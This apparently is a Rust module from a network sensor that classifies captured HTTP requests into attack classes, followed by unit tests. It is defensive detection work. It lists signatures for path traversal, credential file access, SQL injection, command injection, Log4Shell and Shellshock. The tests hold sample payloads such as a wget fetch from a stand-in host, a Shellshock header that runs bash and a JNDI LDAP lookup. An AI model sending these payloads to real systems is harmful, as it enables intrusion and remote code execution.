//! Classifies a captured HTTP request as an attack attempt.
//!
//! Output is a set of fixed class tags and nothing else: no request content leaves this module,
//! so the event's credential redaction and `sanitize_value` limits are untouched. A non-empty set
//! makes the handler mark the event `authenticated` (the sensor's claim that this was an attack
//! and not a bare probe, see `sensor_wire::origin`) and record the tags under
//! `metadata.http_attack`. That puts the source on the existing path to the operator-approved
//! blocklist feed; the sensor itself blocks nothing and the request is answered as before.
//!
//! One matched request is enough to reach the aggressive tier, so every rule favors a precise
//! signature over a broad one: a rule that fires on ordinary traffic would nominate innocent
//! sources. Rules read the decoded, lowercased, whitespace-collapsed form of each field, since
//! the usual evasion is encoding, case and comment padding. They do not try to be a WAF: a
//! request they miss is recorded exactly as before.

/// Everything the classifier reads of one request. All fields are the raw text as received.
pub struct RequestView<'a> {
    pub path: &'a str,
    pub query: Option<&'a str>,
    pub user_agent: Option<&'a str>,
    /// The request line and header lines, for payloads carried in a header.
    pub head: &'a str,
    pub body: &'a str,
}

/// Class tags in the fixed order they are reported.
pub const CLASSES: [&str; 6] = [
    "path_traversal",
    "sensitive_file",
    "sql_injection",
    "command_injection",
    "exploit_probe",
    "scanner_ua",
];

/// Matched classes, in [`CLASSES`] order, without repeats. Empty for an ordinary request.
pub fn classify(req: &RequestView<'_>) -> Vec<&'static str> {
    let path = normalize(req.path);
    let query = req.query.map(normalize).unwrap_or_default();
    let body = normalize(req.body);
    let head = normalize(req.head);
    let user_agent = req.user_agent.map(normalize).unwrap_or_default();
    let params = [path.as_str(), query.as_str(), body.as_str()];

    let mut hit = [false; CLASSES.len()];
    hit[0] = params.iter().any(|f| path_traversal(f));
    hit[1] = sensitive_file(&path);
    hit[2] = params.iter().any(|f| sql_injection(f));
    hit[3] = params
        .iter()
        .chain(std::iter::once(&head.as_str()))
        .any(|f| command_injection(f));
    hit[4] = exploit_probe(&path, &query, &head, &body);
    hit[5] = scanner_user_agent(&user_agent);

    CLASSES
        .iter()
        .zip(hit)
        .filter_map(|(class, hit)| hit.then_some(*class))
        .collect()
}

/// Percent-decode twice (a double-encoded payload is the common evasion), turn `+` into a space,
/// drop SQL block comments used as padding, lowercase, and collapse whitespace runs.
fn normalize(raw: &str) -> String {
    let decoded = percent_decode(&percent_decode(raw));
    let decoded = decoded
        .replace('+', " ")
        .replace("/**/", " ")
        .to_lowercase();
    let mut out = String::with_capacity(decoded.len());
    let mut space = false;
    for c in decoded.chars() {
        if c.is_whitespace() {
            space = true;
            continue;
        }
        if space && !out.is_empty() {
            out.push(' ');
        }
        space = false;
        out.push(c);
    }
    out
}

fn percent_decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'%'
            && i + 2 < bytes.len()
            && let (Some(hi), Some(lo)) = (hex(bytes[i + 1]), hex(bytes[i + 2]))
        {
            out.push(hi << 4 | lo);
            i += 3;
            continue;
        }
        out.push(bytes[i]);
        i += 1;
    }
    String::from_utf8_lossy(&out).into_owned()
}

fn hex(b: u8) -> Option<u8> {
    (b as char).to_digit(16).map(|d| d as u8)
}

fn path_traversal(f: &str) -> bool {
    const TARGETS: [&str; 6] = [
        "/etc/passwd",
        "/etc/shadow",
        "/proc/self/",
        "boot.ini",
        "windows/win.ini",
        "windows\\win.ini",
    ];
    f.contains("../") || f.contains("..\\") || TARGETS.iter().any(|t| f.contains(t))
}

fn sensitive_file(path: &str) -> bool {
    const SEGMENTS: [&str; 8] = [
        "/.env",
        "/.git/",
        "/.svn/",
        "/.aws/",
        "/.ssh/",
        "/.htpasswd",
        "/wp-config.php.",
        "/.ds_store",
    ];
    SEGMENTS.iter().any(|s| path.contains(s))
        || path.ends_with("/.git")
        || path.ends_with("/wp-config.php~")
        || path.ends_with("/id_rsa")
}

fn sql_injection(f: &str) -> bool {
    const SIGNATURES: [&str; 12] = [
        "union select",
        "union all select",
        "' or '1'='1",
        "' or 1=1",
        " or 1=1--",
        "sleep(",
        "benchmark(",
        "pg_sleep(",
        "waitfor delay",
        "information_schema",
        "extractvalue(",
        "updatexml(",
    ];
    SIGNATURES.iter().any(|s| f.contains(s))
}

/// A shell separator, or a command substitution, followed by a command an attacker runs.
fn command_injection(f: &str) -> bool {
    const COMMANDS: [&str; 16] = [
        "wget",
        "curl",
        "bash",
        "sh",
        "nc",
        "ncat",
        "cat",
        "id",
        "uname",
        "whoami",
        "chmod",
        "python",
        "perl",
        "busybox",
        "tftp",
        "powershell",
    ];
    if f.contains("/bin/sh") || f.contains("/bin/bash") || f.contains("cmd.exe /c") {
        return true;
    }
    let boundary = |next: Option<char>| match next {
        None => true,
        Some(c) => c.is_whitespace() || ";|&)`<>".contains(c),
    };
    let mut starts: Vec<usize> = Vec::new();
    for (at, c) in f.char_indices() {
        if matches!(c, ';' | '|' | '&' | '`') {
            starts.push(at + c.len_utf8());
        } else if c == '$' && f[at + 1..].starts_with('(') {
            starts.push(at + 2);
        }
    }
    starts.iter().any(|&start| {
        let rest = f[start..].trim_start();
        COMMANDS.iter().any(|cmd| {
            rest.strip_prefix(cmd).is_some_and(|after| {
                boundary(after.chars().next()) && argument_like(after.trim_start())
            })
        })
    })
}

/// What follows a command word in an attack: nothing, a flag, a path or URL, a variable, a quote
/// or another shell operator. A plain word ("; id like that") is prose, not a command line.
fn argument_like(token: &str) -> bool {
    match token.chars().next() {
        None => true,
        Some(c) => {
            "-/.$'\"|;&)`<>".contains(c) || token.starts_with("http") || token.starts_with("ftp")
        }
    }
}

/// Requests for a specific, known-exploited endpoint or payload shape.
fn exploit_probe(path: &str, query: &str, head: &str, body: &str) -> bool {
    const PATHS: [&str; 6] = [
        "/vendor/phpunit/phpunit/src/util/php/eval-stdin.php",
        "/invokefunction",
        "/actuator/gateway/routes",
        "/cgi-bin/.%2e/",
        "/hnap1/",
        "/boaform/admin/formlogin",
    ];
    // Applies to every field: the payload rides wherever the vulnerable code reads.
    const PAYLOADS: [&str; 6] = [
        "${jndi:",
        "class.module.classloader",
        "auto_prepend_file",
        "allow_url_include",
        "%{(#_='multipart",
        "(#_memberaccess",
    ];
    if PATHS.iter().any(|p| path.contains(p)) {
        return true;
    }
    let fields = [path, query, head, body];
    if fields
        .iter()
        .any(|f| PAYLOADS.iter().any(|p| f.contains(p)) || obfuscated_jndi(f))
    {
        return true;
    }
    // Shellshock: a function definition as a header value.
    head.contains(": () {") || head.contains(":() {")
}

/// `${${lower:j}ndi:...}` style rewrites of the Log4Shell lookup.
fn obfuscated_jndi(f: &str) -> bool {
    f.contains("${${")
        && f.contains("ndi")
        && (f.contains(":ldap") || f.contains(":rmi") || f.contains(":dns"))
}

fn scanner_user_agent(ua: &str) -> bool {
    // Offensive tooling only. Research crawlers (Censys, Shodan, zgrab, masscan) are scanners but
    // not attackers, and the feed is not the place to list them.
    const TOOLS: [&str; 8] = [
        "sqlmap",
        "nikto",
        "acunetix",
        "wpscan",
        "dirbuster",
        "gobuster",
        "nuclei",
        "havij",
    ];
    TOOLS.iter().any(|t| ua.contains(t))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn view<'a>(path: &'a str, query: Option<&'a str>) -> RequestView<'a> {
        RequestView {
            path,
            query,
            user_agent: Some("Mozilla/5.0 (X11; Linux x86_64) Firefox/126.0"),
            head: "GET / HTTP/1.1\r\nHost: example.test\r\nAccept: */*",
            body: "",
        }
    }

    #[test]
    fn ordinary_requests_match_nothing() {
        for (path, query) in [
            ("/", None),
            ("/index.html", None),
            ("/robots.txt", None),
            ("/search", Some("q=union+station+timetable")),
            (
                "/blog/how-to-select-a-sleeping-bag",
                Some("page=2&sort=asc"),
            ),
            ("/api/items", Some("id=7;id=8&sh=1")),
            ("/docs/environment-variables", None),
            ("/img/logo.png", Some("v=3")),
            ("/files", Some("name=a..b")),
        ] {
            assert!(classify(&view(path, query)).is_empty(), "{path} {query:?}");
        }
    }

    #[test]
    fn each_class_matches_its_signature_and_only_that_class() {
        let cases: [(RequestView<'_>, &str); 9] = [
            (view("/../../etc/passwd", None), "path_traversal"),
            (
                view("/download", Some("f=..%2f..%2fetc%2fpasswd")),
                "path_traversal",
            ),
            (view("/.env", None), "sensitive_file"),
            (view("/site/.git/config", None), "sensitive_file"),
            (
                view("/item", Some("id=1+UNION+SELECT+1,2,3")),
                "sql_injection",
            ),
            (
                view("/item", Some("id=1/**/union/**/select/**/1")),
                "sql_injection",
            ),
            (
                view("/ping", Some("host=1.1.1.1;wget http://x.test/a")),
                "command_injection",
            ),
            (
                view("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", None),
                "exploit_probe",
            ),
            (
                view("/x", Some("a=%24%7Bjndi:ldap://x.test/a%7D")),
                "exploit_probe",
            ),
        ];
        for (req, class) in cases {
            assert_eq!(classify(&req), vec![class], "{} {:?}", req.path, req.query);
        }
    }

    #[test]
    fn encoding_and_case_do_not_evade() {
        for query in [
            "id=1%2520UnIoN%2520SeLeCt%25201",
            "id=1%20UNION%0aSELECT%201",
            "id=1+union+all+select+null",
        ] {
            assert_eq!(
                classify(&view("/p", Some(query))),
                vec!["sql_injection"],
                "{query}"
            );
        }
        assert_eq!(
            classify(&view("/%2e%2e/%2e%2e/etc/passwd", None)),
            vec!["path_traversal"]
        );
    }

    #[test]
    fn a_body_and_a_header_are_read_too() {
        let mut req = view("/login", None);
        req.body = "user=a&note=1' OR '1'='1";
        assert_eq!(classify(&req), vec!["sql_injection"]);

        let mut req = view("/", None);
        req.head = "GET / HTTP/1.1\r\nUser-Agent: () { :;}; /bin/bash -c id\r\nHost: a";
        assert_eq!(classify(&req), vec!["command_injection", "exploit_probe"]);

        let mut req = view("/", None);
        req.head = "GET / HTTP/1.1\r\nX-Api-Version: ${jndi:ldap://x.test/a}";
        assert_eq!(classify(&req), vec!["exploit_probe"]);
    }

    #[test]
    fn a_scanner_tool_user_agent_matches_but_a_research_crawler_does_not() {
        let mut req = view("/", None);
        req.user_agent = Some("sqlmap/1.7.2#stable (https://sqlmap.org)");
        assert_eq!(classify(&req), vec!["scanner_ua"]);
        for ua in [
            "Mozilla/5.0 (compatible; CensysInspect/1.1)",
            "zgrab/0.x",
            "masscan/1.3",
        ] {
            req.user_agent = Some(ua);
            assert!(classify(&req).is_empty(), "{ua}");
        }
    }

    #[test]
    fn classes_are_reported_in_fixed_order_without_repeats() {
        let mut req = view(
            "/../../etc/passwd",
            Some("a=1 union select 1&b=1 union select 2"),
        );
        req.user_agent = Some("Nikto/2.5");
        assert_eq!(
            classify(&req),
            vec!["path_traversal", "sql_injection", "scanner_ua"]
        );
    }

    #[test]
    fn command_words_need_a_separator_and_a_boundary() {
        // `;id` as a parameter name is not a command; `;id ` is.
        assert!(!command_injection("a=1;id=2"));
        assert!(!command_injection("a=1&shell=2"));
        assert!(command_injection("a=1;id"));
        assert!(command_injection("a=$(whoami)"));
        assert!(command_injection("a=`uname -a`"));
        assert!(command_injection("a=1|cat /etc/hosts"));
    }

    /// Ordinary traffic that contains attack-looking words. One false match nominates an innocent
    /// source for the aggressive tier, so every entry here must stay unmatched.
    #[test]
    fn benign_traffic_with_attack_looking_words_matches_nothing() {
        let browser = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36";
        let paths_and_queries: [(&str, Option<&str>); 22] = [
            ("/search", Some("q=how+to+select+a+union+rep")),
            ("/search", Some("q=sleep+tracker+app")),
            ("/search", Some("q=cat+food+and+dog+food")),
            ("/search", Some("q=curl+vs+wget+which+is+better")),
            ("/search", Some("q=bash+scripting+tutorial")),
            ("/search", Some("q=/etc/hosts+file+explained")),
            ("/docs/information-architecture", None),
            (
                "/blog/the-union-of-two-sets",
                Some("utm_source=news&utm_medium=email"),
            ),
            ("/product/12345", Some("color=black;size=m")),
            ("/product/12345", Some("ref=a|b&x=1")),
            ("/wp-content/uploads/2024/05/photo.jpg", None),
            ("/wp-json/wp/v2/posts", Some("per_page=10&_embed=1")),
            ("/static/js/app.3f2a.js", None),
            (
                "/api/v1/users/42/orders",
                Some("status=shipped&limit=50&offset=0"),
            ),
            (
                "/callback",
                Some("code=4%2F0AX4XfWh&state=xyz&scope=email%20profile"),
            ),
            (
                "/redirect",
                Some("url=https%3A%2F%2Fexample.test%2Fa%3Fb%3D1%26c%3D2"),
            ),
            ("/files/report..final.pdf", None),
            ("/.well-known/acme-challenge/abc123", None),
            ("/.well-known/security.txt", None),
            ("/favicon.ico", None),
            ("/sitemap.xml", None),
            ("/health", None),
        ];
        for (path, query) in paths_and_queries {
            let mut req = view(path, query);
            req.user_agent = Some(browser);
            assert!(classify(&req).is_empty(), "{path} {query:?}");
        }

        let bodies = [
            r#"{"query":"select a product","note":"union members only","timeout":"sleep"}"#,
            "comment=I+think+we+should+curl+up+with+a+good+book%3B+id+like+that",
            "title=Intro+to+SQL%3A+SELECT+and+JOIN&body=Use+UNION+to+combine+rows",
            "email=a%40example.test&password=hunter2&remember=1",
            "name=O%27Brien&city=San+Dimas",
            "q=cmd+line+tips%3B+sh+is+a+shell",
        ];
        for body in bodies {
            let mut req = view("/submit", None);
            req.body = body;
            assert!(classify(&req).is_empty(), "{body}");
        }

        let mut req = view("/", None);
        req.head = "GET / HTTP/1.1\r\nHost: example.test\r\nAccept: text/html,application/xhtml+xml;q=0.9,*/*;q=0.8\r\nCookie: a=1; id=2; sh=3\r\nAccept-Language: en-US,en;q=0.9\r\nReferer: https://example.test/search?q=union+select\r\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:126.0) Gecko/20100101 Firefox/126.0";
        assert!(classify(&req).is_empty());
    }
}
